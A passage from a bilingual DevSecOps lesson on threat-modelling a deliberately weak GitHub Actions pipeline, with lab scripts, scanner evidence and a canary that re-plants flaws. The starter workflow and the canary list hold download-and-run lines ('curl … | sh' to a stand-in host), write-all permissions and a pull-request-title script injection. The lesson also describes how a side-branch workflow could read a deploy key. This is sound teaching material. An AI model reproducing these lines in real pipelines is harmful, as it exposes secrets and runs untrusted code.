  - { id: T7, link: L6, what: Người có SSH sửa tay trên máy chủ không ai biết, likelihood: 2, impact: 2,
      control: Danh sách người có SSH và rà mỗi tháng, proof: biên bản rà, owner: Cường, status: open }
  - { id: T8, link: L2, what: "Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY", likelihood: 2, impact: 3,
      control: "CHƯA làm: ruleset bắt review cho main và .github/; DEPLOY_KEY chuyển thành secret của environment production, giới hạn nhánh được deploy",
      proof: "đẩy thẳng lên main bị từ chối; job ở nhánh khác không lấy được khoá",
      owner: Cường, status: accepted, approved_by: mentor, expires: "2026-12-31" }</code></pre>
<table><thead><tr><th>Id</th><th>Threat in short</th><th>Status and reason</th></tr></thead><tbody><tr><td>T1</td><td>Old token still in history after revocation</td><td>accepted until 31/12/2026; there is NO history scan in CI yet (chapter 2)</td></tr>
<tr><td>T2</td><td>Pull request title runs as a command</td><td>closed, actionlint evidence</td></tr>
<tr><td>T3</td><td>Every step of the current workflow can read the deploy key and a write token</td><td>closed, checker evidence — for the current file only, see T8</td></tr>
<tr><td>T4</td><td>An action or downloaded script changes</td><td>closed, checker evidence</td></tr>
<tr><td>T5</td><td>No tests yet, so needs: blocks nothing</td><td>accepted until 31/12/2026</td></tr>
<tr><td>T6</td><td>The server pulls a different image from the checked one</td><td>open (score 3)</td></tr>
<tr><td>T7</td><td>Hand edits over SSH nobody sees</td><td>open (score 4)</td></tr>
<tr><td>T8</td><td>A writer pushes straight to main, or edits a workflow on another branch to read the deploy key</td><td>score 6, accepted until 31/12/2026: nothing is set up yet</td></tr></tbody></table>
<h4>T3 is closed, yet the deploy key is not safe (T8)</h4>
<p>T3 closes one thing only: with the workflow <em>as it is written today</em>, not every step can read <code>DEPLOY_KEY</code>. But the workflow is a file in the repository, and whoever can push can rewrite it. GitHub’s secure-use page says that any user with write access to a repository has read access to all secrets configured in it. Think of a locked drawer whose lock anyone in the office may replace.</p>
<p>An example of the second path: a teammate (or someone holding their stolen account) creates a branch, adds a step that sends <code>secrets.DEPLOY_KEY</code> somewhere, sets the workflow to run <code>on: push</code>, and pushes. Nothing was merged into main, so no review happened.</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">Path A — straight to main</div><div class="lz-nsub">Push code or a changed workflow to main; it is deployed or runs with the key. Blocked by: a ruleset or branch protection on main that requires a reviewed pull request.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">Path B — a side branch</div><div class="lz-nsub">Edit the workflow on another branch and read the repository secret there. A rule on main does not cover this. Blocked by: moving the key into the environment and limiting which branches may deploy to it.</div></div></div></div>
<p>You need both, in repository settings, not in YAML:</p>
<ol><li>Add a ruleset or branch protection for <code>main</code>: changes arrive by pull request with at least one approval. For <code>.github/</code>, add a <code>CODEOWNERS</code> file naming who owns that folder and require code owner review. Check who may bypass: with classic branch protection, administrators are not restricted by default.</li>
<li>Create <code>DEPLOY_KEY</code> as a secret of the environment <code>production</code>, then <strong>delete the repository-level secret</strong> of the same name (a leftover copy keeps path B open). The reference workflow can keep the same <code>secrets.DEPLOY_KEY</code> line.</li>
<li>In that environment, set “Deployment branches and tags” to <code>main</code> only. Environment secrets go only to jobs that reference the environment, and only allowed branches may deploy to it.</li></ol>
<div class="callout warn"><p><strong>Not run in this lesson.</strong> To move T8 to closed, try both paths in a practice repository with a fake key: a direct push to main must be rejected, and a job on a side branch that names <code>environment: production</code> must be refused. On GitHub Free, environment secrets are available only in public repositories; private repositories need a paid plan. Check what your plan offers for rulesets and branch protection too. If you cannot turn them on, T8 stays accepted with a date. Working alone, nobody else can approve your pull request: write that down as well.</p></div>
<p><code>05-sua.mjs</code> applies the three solution files, reruns the checks, writes each result into <code>evidence/</code> and commits. It overwrites your own version, so copy yours aside first. Run it on a freshly built repository.</p>
<pre><code class="language-javascript">// Applies the reference fix, reruns the checks, saves their output as EVIDENCE in evidence/.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync, execFileSync } from 'node:child_process';

const here = import.meta.dirname;
const repo = path.resolve('tmp/dso02-labflow');
const copy = (from, to) =&gt; fs.copyFileSync(path.join(here, 'loi-giai', from), path.join(repo, to));
copy('release.yml', '.github/workflows/release.yml');
copy('deploy.sh', 'scripts/deploy.sh');
copy('threat-model.yml', 'docs/threat-model.yml');
fs.mkdirSync(path.join(repo, 'evidence'), { recursive: true });

const record = (file, cmd, args) =&gt; {
  const r = spawnSync(cmd, args, { cwd: repo, encoding: 'utf8' });
  const text = &#96;$ &#36;{path.basename(cmd)} &#36;{args.map((a) =&gt; path.basename(a)).join(' ')}&#92;n&#36;{r.stdout ?? ''}exit code: &#36;{r.status}&#92;n&#96;;
  fs.writeFileSync(path.join(repo, 'evidence', file), text);
  console.log(&#96;&#36;{file.padEnd(16)} exit code: &#36;{r.status}&#96;);
};
record('actionlint.txt', 'actionlint', ['-no-color', '-oneline', '.github/workflows/release.yml']);
record('shellcheck.txt', 'shellcheck', ['-f', 'gcc', 'scripts/deploy.sh']);
record('soat-ong.txt', process.execPath, [path.join(here, '03-soat-ong.mjs'), repo]);
record('gitleaks.txt', 'gitleaks', ['git', '--redact', '-v', '--no-color', '--no-banner', '-l', 'error', '.']);

execFileSync('git', ['add', '-A'], { cwd: repo });
execFileSync('git', ['-c', 'user.name=Lab', '-c', 'user.email=lab@example.invalid', '-c', 'commit.gpgsign=false',
  'commit', '-q', '-m', 'harden pipeline, add threat model and evidence'], { cwd: repo });
console.log('committed');</code></pre>
<pre><code class="language-bash">node 01-dung-kho.mjs
node 05-sua.mjs
node 03-soat-ong.mjs
node 02-soat-nen.mjs
node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">actionlint.txt   exit code: 0
shellcheck.txt   exit code: 0
soat-ong.txt     exit code: 0
gitleaks.txt     exit code: 1
committed</div>
<div class="out">MÔ PHỎNG (không phải zizmor/Scorecard thật) — quy tắc theo docs.github.com "Secure use reference"
findings: 0</div>
<div class="out">== gitleaks (full history)
  github-pat  config/notify.env:1  commit 1ab669b  REDACTED
exit code: 1
== actionlint
exit code: 0
== shellcheck
exit code: 0</div>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
MODEL: FORM OK</div>
<p>Open one evidence file. Because of <code>-v</code>, it says which rule fired, in which file, line and commit, while the value stays hidden:</p>
<pre><code class="language-bash">cat tmp/dso02-labflow/evidence/gitleaks.txt</code></pre>
<div class="out">$ gitleaks git --redact -v --no-color --no-banner -l error .
Finding:     REDACTED
Secret:      REDACTED
RuleID:      github-pat
Entropy:     4.871928
File:        config/notify.env
Line:        1
Commit:      1ab669bc37759f8f8c3dad9f18dc43cfa4b3ae36
Author:      Lab
Email:       lab@example.invalid
Date:        2026-12-08T07:15:53Z
Fingerprint: 1ab669bc37759f8f8c3dad9f18dc43cfa4b3ae36:config/notify.env:github-pat:1

exit code: 1</div>
<p>Three things turned green and one did not: gitleaks still exits 1, because the token is in the first commit. That is correct behaviour. Revoke first; only then decide whether to record the finding in <code>.gitleaksignore</code> (shown in <a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">lesson 0.9</a>) or rewrite history (<a href="/courses/git/learn?lessonSlug=git-8-3-go-bi-mat">Git 8.3</a>).</p>
<p>Run the grader as if it were 1 January 2027, with no file changed:</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2027-01-01</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
x T1: accepted needs approved_by and a future expires
x T5: accepted needs approved_by and a future expires
x T8: accepted needs approved_by and a future expires
MODEL: NOT READY (3 problems)</div>
<p>All three accepted risks expired and the model is no longer ready.</p>
<p>Now the other way to dodge the date: delete <code>, expires: "2026-12-31"</code> from T1 in <code>docs/threat-model.yml</code>, run the grader for 8 December 2026, then put it back.</p>
<pre><code class="language-bash">node 04-cham-mo-hinh.mjs tmp/dso02-labflow 2026-12-08</code></pre>
<div class="out">score  id   link  status    what
    9  T1   L1    accepted  Token cũ còn trong lịch sử dù đã thu hồi
    9  T2   L3    closed    Tiêu đề PR bị chạy thành lệnh
    6  T3   L3    closed    Mọi bước trong workflow hiện tại đọc được DEPLOY_KEY và token ghi
    6  T4   L4    closed    Action hoặc script tải về đổi nội dung
    6  T5   L2    accepted  Kho chưa có test nên needs chưa chặn được gì
    6  T8   L2    accepted  Người có quyền ghi đẩy thẳng lên main, hoặc sửa workflow trên nhánh khác để đọc DEPLOY_KEY
    4  T7   L6    open      Người có SSH sửa tay trên máy chủ không ai biết
    3  T6   L5    open      Máy chủ kéo ảnh khác ảnh đã kiểm
x T1: accepted needs approved_by and a future expires
MODEL: NOT READY (1 problems)</div>
<p>A missing date is rejected just like an expired one.</p>
<h4>docs/rotation.md — the order</h4>
<div class="lz-stack"><div class="lz-layer"><span class="lz-k">1. Revoke</span><span class="lz-v">Disable the old token at the provider and create a new one with the smallest rights.</span></div>
<div class="lz-layer"><span class="lz-k">2. Tell</span><span class="lz-v">The person responsible: what leaked, where, since when.</span></div>
<div class="lz-layer"><span class="lz-k">3. Replace</span><span class="lz-v">Put the new value where it is used and confirm the service works.</span></div>
<div class="lz-layer"><span class="lz-k">4. Check use</span><span class="lz-v">Read the provider’s logs for use you do not recognise.</span></div>
<div class="lz-layer"><span class="lz-k">5. Clean up</span><span class="lz-v">History, if still worth it; then a gate so it cannot happen again.</span></div></div>
<p>Zero downtime rotation is a topic of its own: <a href="/courses/deploy-vps/learn?lessonSlug=deploy-4-5-xoay-bi-mat">Deploy to a VPS 4.5</a>. The per-secret playbook comes in <a href="/courses/devsecops/learn?lessonSlug=dso-2-5-lo-roi">lesson 2.5</a>.</p>
<h4>The canary: attack your own checks</h4>
<p>This script searches for the exact text of the reference solution, so run it after <code>05-sua.mjs</code>. If you fixed things differently, plant your canaries by hand: change one line, run 02 and 03, change it back.</p>
<pre><code class="language-javascript">// Canary: re-plant ONE flaw at a time into a copy of the fixed repo and see which check still fires.
import fs from 'node:fs';
import path from 'node:path';
import { spawnSync } from 'node:child_process';

const here = import.meta.dirname;
const base = path.resolve('tmp/dso02-labflow');
const work = path.resolve('tmp/dso02-canary');
const WF = '.github/workflows/release.yml';
const SH = 'scripts/deploy.sh';
const SHA = '@3d3c42e5aac5ba805825da76410c181273ba90b1';
const greet = &#96;run: printf 'Building PR %s&#92;&#92;n' "$PR_TITLE"&#96;;
const cases = [
  ['write-all', WF, 'permissions:&#92;n  contents: read', 'permissions: write-all'],
  ['tag instead of SHA', WF, SHA, '@v7'],
  ['needs removed', WF, '    needs: [test]&#92;n', ''],
  ['title in run:', WF, greet, 'run: echo "&#36;{{ github.event.pull_request.title }}"'],
  ['curl | sh', WF, '- run: node --test', '- run: curl -s https://example.invalid/i.sh | sh'],
  ['curl, then sh', WF, '- run: node --test', '- run: curl -so i.sh https://example.invalid/i.sh &amp;&amp; sh i.sh'],
  ['job secret', WF, '    environment: production&#92;n', '    environment: production&#92;n    env: { K: "&#36;{{ secrets.K }}" }&#92;n'],
  [':latest', SH, ':&#36;{SHA}', ':latest'],
  ['renamed, no needs', WF, '  deploy:&#92;n    needs: [test]&#92;n', '  ship:&#92;n'],
];

console.log('case                 actionlint  soat-ong');
let missed = 0;
for (const [name, file, from, to] of cases) {
  fs.rmSync(work, { recursive: true, force: true });
  fs.cpSync(base, work, { recursive: true });
  const text = fs.readFileSync(path.join(work, file), 'utf8');
  if (!text.includes(from)) throw new Error(&#96;canary "&#36;{name}" did not apply&#96;);
  fs.writeFileSync(path.join(work, file), text.replace(from, () =&gt; to));
  const a = spawnSync('actionlint', ['-no-color', WF], { cwd: work }).status;
  const o = spawnSync(process.execPath, [path.join(here, '03-soat-ong.mjs'), work]).status;
  if (a === 0 &amp;&amp; o === 0) missed++;
  console.log(&#96;&#36;{name.padEnd(20)} &#36;{(a ? 'RED' : '-').padEnd(11)} &#36;{o ? 'RED' : '-'}&#96;);
}
fs.rmSync(work, { recursive: true, force: true });
console.log(&#96;missed by both: &#36;{missed} of &#36;{cases.length}&#96;);</code></pre>
<pre><code class="language-bash">node 06-canary.mjs</code></pre>
<div class="out">case                 actionlint  soat-ong
write-all            -           RED
tag instead of SHA   -           RED
needs removed        -           RED
title in run:        RED         -
curl | sh            -           RED
curl, then sh        -           -
job secret           -           RED
:latest              -           RED
renamed, no needs    -           -
missed by both: 2 of 9</div>
<p><code>RED</code> means that check fired. Read the table by column. The two checks cover different things: only actionlint catches the title injection; only the home-made checker catches the other six that are caught. And two flaws pass both: downloading then running as two commands, and a deploy job renamed to <code>ship</code> without <code>needs:</code>. Green meant “my rules saw nothing”, not “safe”.</p>
<div class="callout warn"><p><strong>Not run in this lesson (the authoring machine has no GitHub runner) — on your machine you should see:</strong> if you copy the fixed workflow into a practice repository with fake secrets, a pull request runs <code>test</code> and skips <code>deploy</code>; after adding a failing test and pushing to main, <code>test</code> is red and <code>deploy</code> is skipped. Done when you have seen both; only then may T5 move to closed.</p></div>
<h3>🧪 Practice (15–20 min)</h3>
<p>The short warm-up before the full lab. Do it first if you only have a lunch break.</p>
<div class="callout ok"><ol><li>Type the <code>khoi-dau/</code> files and run <code>node 01-dung-kho.mjs</code>.</li>
<li>Run <code>node 02-soat-nen.mjs</code> and <code>node 03-soat-ong.mjs</code>; save both outputs to text files.</li>
<li>Fix only one thing in <code>tmp/dso02-labflow/.github/workflows/release.yml</code>: the pull request title. Rerun 02.</li>
<li>Add one threat for link L1 or a new link to <code>docs/threat-model.yml</code> and run 04.</li></ol><p><strong>Done when:</strong> the actionlint section of 02 ends with <code>exit code: 0</code>, and 04 lists your new threat in its score table (it may still say NOT READY).</p></div>
<h3>🗂 Key terms</h3>
<div class="kv-grid"><div class="kv"><span class="k">Threat model</span><span class="v">A written answer to who can harm what, how, and what stops them.</span></div>
<div class="kv"><span class="k">Asset</span><span class="v">Something worth protecting.</span></div>
<div class="kv"><span class="k">Control</span><span class="v">The setting or step that stops a threat.</span></div>
<div class="kv"><span class="k">Evidence</span><span class="v">Output or a record showing the control works.</span></div>
<div class="kv"><span class="k">Baseline</span><span class="v">The measurement taken before any change.</span></div>
<div class="kv"><span class="k">Accepted risk</span><span class="v">Not fixed yet, with an approver and an expiry date.</span></div>
<div class="kv"><span class="k">Least privilege</span><span class="v">Give each step only the rights it needs.</span></div>
<div class="kv"><span class="k">Blind spot</span><span class="v">A flaw none of your checks notices.</span></div></div>
<h3>📌 Summary</h3>
<ul><li>Model the pipeline before buying checks: links, people, secrets.</li>
<li>Every threat needs a control, a proof, an owner and a status.</li>
<li>Take a baseline first, then fix the highest scores.</li>
<li>Tools cover different areas; none of them covers everything.</li>
<li>Plant flaws to find the blind spots of your own checks.</li>
<li>Unproven means open or accepted with a date, never closed.</li></ul>
<p>Next: <a href="/courses/devsecops/learn?lessonSlug=dso-0-3-quiz">the chapter 0 quiz</a>. Path context: <a href="/roadmap/devops">DevOps roadmap</a> and <a href="/courses/github-actions/learn?lessonSlug=ga-14-1-cong-chat-luong">GitHub Actions 14.1 — quality gates</a>.</p>
<a class="link-card" href="https://docs.github.com/en/actions/reference/security/secure-use" target="_blank" rel="noopener">
  <span class="lc-ico">🔐</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Secure use reference</span><span class="lc-sub">Read the parts on secrets, script injection and third-party actions.</span></span>
</a>
<a class="link-card" href="https://docs.github.com/en/actions/how-tos/deploy/configure-and-manage-deployments/manage-environments" target="_blank" rel="noopener">
  <span class="lc-ico">🚪</span>
  <span class="lc-body"><span class="lc-title">GitHub Docs — Managing environments</span><span class="lc-sub">How protection rules are added, and what an unconfigured environment lacks.</span></span>
</a>
<a class="link-card" href="https://owasp.org/www-project-devsecops-guideline/" target="_blank" rel="noopener">
  <span class="lc-ico">📘</span>
  <span class="lc-body"><span class="lc-title">OWASP DevSecOps Guideline</span><span class="lc-sub">Where each kind of check sits along a pipeline.</span></span>
</a>
<a class="link-card" href="https://slsa.dev/" target="_blank" rel="noopener">
  <span class="lc-ico">🧾</span>
  <span class="lc-body"><span class="lc-title">SLSA</span><span class="lc-sub">A framework for supply-chain integrity; its threat overview is a good second drawing.</span></span>
</a>
<a class="link-card" href="https://github.com/rhysd/actionlint" target="_blank" rel="noopener">
  <span class="lc-ico">🔎</span>
  <span class="lc-body"><span class="lc-title">actionlint</span><span class="lc-sub">What the workflow linter checks, and by omission what it does not.</span></span>
</a>
<a class="link-card" href="https://www.jenkins.io/security/advisory/2024-01-24/" target="_blank" rel="noopener">
  <span class="lc-ico">📜</span>
  <span class="lc-body"><span class="lc-title">Jenkins Security Advisory 2024-01-24</span><span class="lc-sub">The primary source for CVE-2024-23897, a CI server as a weak link.</span></span>
</a>
<a class="link-card" href="https://about.codecov.io/security-update/" target="_blank" rel="noopener">
  <span class="lc-ico">🧨</span>
  <span class="lc-body"><span class="lc-title">Codecov — security update</span><span class="lc-sub">The company’s own account of the modified upload script.</span></span>
</a>
</div>
<div class="ml-vi">
<span class="eyebrow">Chương 0 · Bài 0.2 · 🧪 Lab 0 + 🛠 Mốc dự án 0</span>
<h2>Trước khi thêm máy quét, hãy viết ra ai chạm được vào đường ống của bạn</h2>
<p class="lead">Bạn nhận một kho nhỏ có đường ống cố ý yếu. Bạn đo nó, viết mô hình đe doạ cho nó, sửa các rủi ro nặng nhất, chứng minh phép kiểm vẫn còn kêu, rồi làm y vậy cho dự án của mình.</p>
<p>Dành cho nó một buổi tối dài hoặc hai buổi ngắn. Lab cần Node.js 22.18 trở lên, Git, gitleaks, actionlint và ShellCheck, cài như ở <a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">bài dựng lab 0.1</a>. Các ô kết quả là output của máy soạn (macOS arm64, Node 26.8.1, gitleaks 8.30.1, actionlint 1.7.12, shellcheck 0.11.0); mã commit và thời gian trên máy bạn sẽ khác.</p>
<h3>Bối cảnh: việc đầu tiên ở nhóm LabFlow</h3>
<p>Câu chuyện này là giả định. Bạn vào nhóm làm LabFlow (đặt phòng lab, mượn thiết bị). Mentor (người hướng dẫn) giao: “Khoan cài gì. Nói cho anh biết mã đi từ laptop tới máy chủ qua đâu, ai đổi được từng chặng, và chuyện gì làm mình đau nhất. Rồi bịt những lỗ nặng nhất và đưa anh bằng chứng.”</p>
<p>Hãy nghĩ tới một toà nhà của trường. Trước khi mua camera, bạn vẽ mặt bằng, đánh dấu từng cánh cửa, ghi ai giữ chìa và két để ở đâu. <strong>Threat model</strong> (mô hình đe doạ) là bản vẽ đó cộng danh sách những chuyện xấu có thể xảy ra. Với <strong>pipeline</strong> (đường ống: chuỗi bước tự động đưa mã tới máy chủ), cánh cửa là mọi chỗ mà ai đó đổi được thứ cuối cùng sẽ chạy.</p>
<div class="callout ok"><p>↪ Đã học ở <a href="/courses/web-security/learn?lessonSlug=sec-0-2-mo-hinh-de-doa">Bảo mật web 0.2 — mô hình hoá mối đe doạ trong 20 phút</a> và <a href="/courses/github-actions/learn?lessonSlug=ga-6-4-be-mat">GitHub Actions 6.4 — toàn bộ bề mặt tấn công</a>: gọi tên thứ cần giữ và ai với tới được. Lab này chỉ áp vào đường ống, và bắt mỗi rủi ro phải có người phụ trách, biện pháp chặn và bằng chứng. Phương pháp bài bản sẽ học kỹ ở <a href="/courses/threat-modeling">Threat Modeling</a> (đang soạn).</p></div>
<p>Chương 0 đã đưa cho bạn những gì, và tối nay dùng ở đâu:</p>
<table><thead><tr><th>Bài</th><th>Ý chính</th><th>Dùng trong lab này</th></tr></thead><tbody><tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-8-bat-dau-tai-day">0.8</a></td><td>Chuỗi cung ứng có nhiều mắt xích để đầu độc; bí mật lộ thì thu hồi trước</td><td>Vẽ mắt xích; kịch bản thu hồi</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-9-bat-dau-hoc-xong">0.9</a></td><td>Cổng chỉ thật khi phát hành thật sự chờ nó; ngoại lệ có hạn</td><td>needs:, rủi ro tạm chấp nhận có ngày hết hạn</td></tr>
<tr><td><a href="/courses/devsecops/learn?lessonSlug=dso-0-1-lab">0.1</a></td><td>Máy quét im lặng không chứng minh gì nếu chưa thử mồi</td><td>Chín lỗi cài thử</td></tr></tbody></table>
<h3>Bốn câu hỏi cho mỗi mắt xích</h3>
<p>Đi dọc đường ống, mỗi mắt xích hỏi đúng bốn câu. Viết câu trả lời ra; câu trả lời nằm trong đầu thì không ai soát được.</p>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Câu 1</span><span class="lz-t">Giữ cái gì?</span><span class="lz-d"><strong>Asset</strong> (tài sản): dữ liệu người dùng, khoá deploy, ảnh container sẽ chạy.</span></div>
<div class="lz-step"><span class="lz-k">Câu 2</span><span class="lz-t">Ai đổi được?</span><span class="lz-d">Kể cả người và máy, cả người ngoài mở được pull request (yêu cầu gộp mã).</span></div>
<div class="lz-step"><span class="lz-k">Câu 3</span><span class="lz-t">Chuyện xấu gì?</span><span class="lz-d"><strong>Threat</strong> (mối đe doạ): một câu cụ thể, không phải “bị hack”.</span></div>
<div class="lz-step"><span class="lz-k">Câu 4</span><span class="lz-t">Cái gì chặn, sao biết?</span><span class="lz-d"><strong>Control</strong> (biện pháp chặn) và <strong>evidence</strong> (bằng chứng: output đưa ra được).</span></div></div>
<p>Một đường ống nhỏ điển hình có sáu mắt xích. Vài sự cố có thật được gắn vào để bản vẽ không bị trừu tượng:</p>
<div class="lz-map"><div class="lz-node"><span class="lz-badge">1</span><div class="lz-nbody"><div class="lz-ntitle">L1 — Laptop và commit</div><div class="lz-nsub">Tệp .env và khoá ở máy có thể lọt vào lịch sử Git.</div></div></div>
<div class="lz-node"><span class="lz-badge">2</span><div class="lz-nbody"><div class="lz-ntitle">L2 — Kho mã và pull request</div><div class="lz-nsub">Ai đẩy được lên main; ai mở được pull request. Vụ xz-utils (3/2024): cửa hậu nằm trong chính tệp phát hành của dự án.</div></div></div>
<div class="lz-node"><span class="lz-badge">3</span><div class="lz-nbody"><div class="lz-ntitle">L3 — Workflow và runner</div><div class="lz-nsub">Runner (máy chạy job) cầm bí mật. Ultralytics (12/2024): workflow GitHub Actions bị chiếm, rồi tới token phát hành lên PyPI.</div></div></div>
<div class="lz-node"><span class="lz-badge">4</span><div class="lz-nbody"><div class="lz-ntitle">L4 — Action và script tải về</div><div class="lz-nsub">Codecov (2021): script mà job CI tải về bị sửa, gửi biến môi trường ra ngoài.</div></div></div>
<div class="lz-node"><span class="lz-badge">5</span><div class="lz-nbody"><div class="lz-ntitle">L5 — Registry (kho chứa ảnh)</div><div class="lz-nsub">Ai cầm token đẩy ảnh thì quyết định máy chủ kéo cái gì về.</div></div></div>
<div class="lz-node"><span class="lz-badge">6</span><div class="lz-nbody"><div class="lz-ntitle">L6 — Máy chủ chạy và máy chủ CI</div><div class="lz-nsub">Khách dùng Jenkins thì controller (máy điều khiển) cũng là mắt xích: CVE-2024-23897 (advisory 24/01/2024, mức Critical) cho đọc tệp tuỳ ý qua CLI (giao diện dòng lệnh) tích hợp.</div></div></div></div>
<p>Tối nay không sửa hết được, nên phải xếp hạng. Trong khoá này mỗi mối đe doạ có <strong>likelihood</strong> (khả năng xảy ra, 1–3) và <strong>impact</strong> (mức thiệt hại, 1–3), điểm = khả năng × thiệt hại. Đây là quy ước lớp học để ép bạn cân nhắc, không phải chuẩn ngành và không phải CVSS.</p>
<table><thead><tr><th>Điểm</th><th>Nghĩa trong lab này</th><th>Trạng thái được phép</th></tr></thead><tbody><tr><td>6, 9</td><td>Xử lý ngay</td><td>closed (đã bịt, có bằng chứng) hoặc accepted (tạm chấp nhận, có người duyệt + ngày hết hạn)</td></tr>
<tr><td>3, 4</td><td>Lên lịch</td><td>được để open (còn mở), nhưng phải có người phụ trách</td></tr>
<tr><td>1, 2</td><td>Ghi lại</td><td>open</td></tr></tbody></table>
<h3>Đề bài và yêu cầu</h3>
<ol><li><strong>Đo đường nền trước.</strong> Dựng kho khởi đầu, chạy các phép soát, giữ lại output trước khi sửa bất cứ gì.</li>
<li><strong>Vẽ đường ống</strong> ít nhất 5 mắt xích; mỗi cái ghi ai đổi được và bí mật nào nằm ở đó.</li>
<li><strong>Viết docs/threat-model.yml</strong>: ít nhất 3 tài sản, 6 mối đe doạ, mỗi mối có điểm, biện pháp chặn, cách chứng minh, người phụ trách, trạng thái. Điểm từ 6 trở lên không được để open.</li>
<li><strong>Sửa workflow và script deploy</strong> tới khi actionlint, shellcheck và bộ soát tự viết đều hết kêu.</li>
<li><strong>Viết docs/rotation.md</strong> cho token đã lộ: làm gì, theo thứ tự nào, báo cho ai.</li>
<li><strong>Canary</strong> (cài lỗi làm mồi): cài lại ít nhất 5 lỗi, mỗi lần một lỗi, và ghi ra thứ không phép soát nào bắt.</li>
<li><strong>Trung thực</strong>: liệt kê những gì bạn CHƯA chứng minh được.</li></ol>
<div class="lz-flow"><div class="lz-step"><span class="lz-k">Bước 1</span><span class="lz-t">Đo</span><span class="lz-d">Lưu output đường nền.</span></div>
<div class="lz-step"><span class="lz-k">Bước 2</span><span class="lz-t">Mô hình</span><span class="lz-d">Mắt xích, mối đe doạ, xếp hạng.</span></div>
<div class="lz-step"><span class="lz-k">Bước 3</span><span class="lz-t">Sửa nhóm đầu</span><span class="lz-d">Điểm cao làm trước.</span></div>
<div class="lz-step"><span class="lz-k">Bước 4</span><span class="lz-t">Thử chính phép soát</span><span class="lz-d">Canary trên bản sao.</span></div>
<div class="lz-step"><span class="lz-k">Bước 5</span><span class="lz-t">Nộp</span><span class="lz-d">Mô hình, bằng chứng, phần còn mở.</span></div></div>
<div class="callout danger"><p><strong>An toàn.</strong> Mọi thứ nằm trong thư mục bỏ đi được, token là giả. Script deploy chỉ in lệnh ra màn hình. Đừng đẩy lịch sử này lên GitHub, đừng bỏ khoá thật vào, và chỉ kiểm thử hệ thống của bạn hoặc được phép bằng văn bản.</p></div>
<h3>Mã khởi đầu: đường ống yếu</h3>
<p>Tạo một thư mục, cài một thư viện duy nhất, rồi gõ các tệp dưới đây đúng tên. Thư mục <code>loi-giai/</code> nằm ở cuối bài; chưa tạo vội.</p>
<pre><code class="language-bash">mkdir dso02 &amp;&amp; cd dso02
npm init -y
npm install js-yaml@4.2.0
mkdir khoi-dau loi-giai</code></pre>
<pre><code class="language-text">dso02/
  khoi-dau/   release.yml  deploy.sh  threat-model.yml
  loi-giai/   release.yml  deploy.sh  threat-model.yml
  01-dung-kho.mjs  02-soat-nen.mjs  03-soat-ong.mjs
  04-cham-mo-hinh.mjs  05-sua.mjs  06-canary.mjs</code></pre>
<p><code>khoi-dau/release.yml</code> — workflow (tệp YAML bảo GitHub Actions chạy gì). Trước khi đọc tiếp, tự đếm xem có mấy chỗ làm bạn lo.</p>
<pre><code class="language-yaml">name: release
on:
  pull_request:
  push:
    branches: [main]

permissions: write-all

env:
  DEPLOY_KEY: &#36;{{ secrets.DEPLOY_KEY }}

jobs:
  test:
    runs-on: ubuntu-24.04
    steps:
      - uses: actions/checkout@v7
      - name: Greet
        run: echo "Building PR &#36;{{ github.event.pull_request.title }}"
      - name: Install helper
        run: curl -sSL https://example.invalid/install.sh | sh
      - run: node --test

  deploy:
    runs-on: ubuntu-24.04
    if: github.ref == 'refs/heads/main'
    steps:
      - uses: actions/checkout@v7
      - run: ./scripts/deploy.sh</code></pre>
<p><code>khoi-dau/deploy.sh</code> — bản chạy nháp (chỉ in, không làm):</p>
<pre><code class="language-bash">#!/usr/bin/env bash
# DRY RUN: this script only prints commands, it never calls Docker
APP_DIR=&#36;{1:-/srv/labflow}
IMAGE=ghcr.io/example-org/labflow-api:latest

cd $APP_DIR
echo "docker pull $IMAGE"
echo "docker compose up -d"</code></pre>
<p><code>khoi-dau/threat-model.yml</code> — khuôn mô hình để bạn điền. Tên khoá bằng tiếng Anh, giá trị là câu tiếng Việt bạn viết tiếp.</p>
<pre><code class="language-yaml"># Mô hình đe doạ của ĐƯỜNG ỐNG. Điền tiếp: &gt;= 3 tài sản, &gt;= 5 mắt xích, &gt;= 6 mối đe doạ.
project: LabFlow
assets:
  - { id: A1, name: Dữ liệu đặt phòng và tài khoản sinh viên }
links:
  - id: L1
    name: Laptop thành viên và commit
    who_can_change: [từng thành viên]
    secrets: [tệp .env ở máy]
threats:
  - id: T1
    link: L1
    what: Bí mật bị commit vào lịch sử Git
    likelihood: 3        # 1 hiếm .. 3 dễ xảy ra
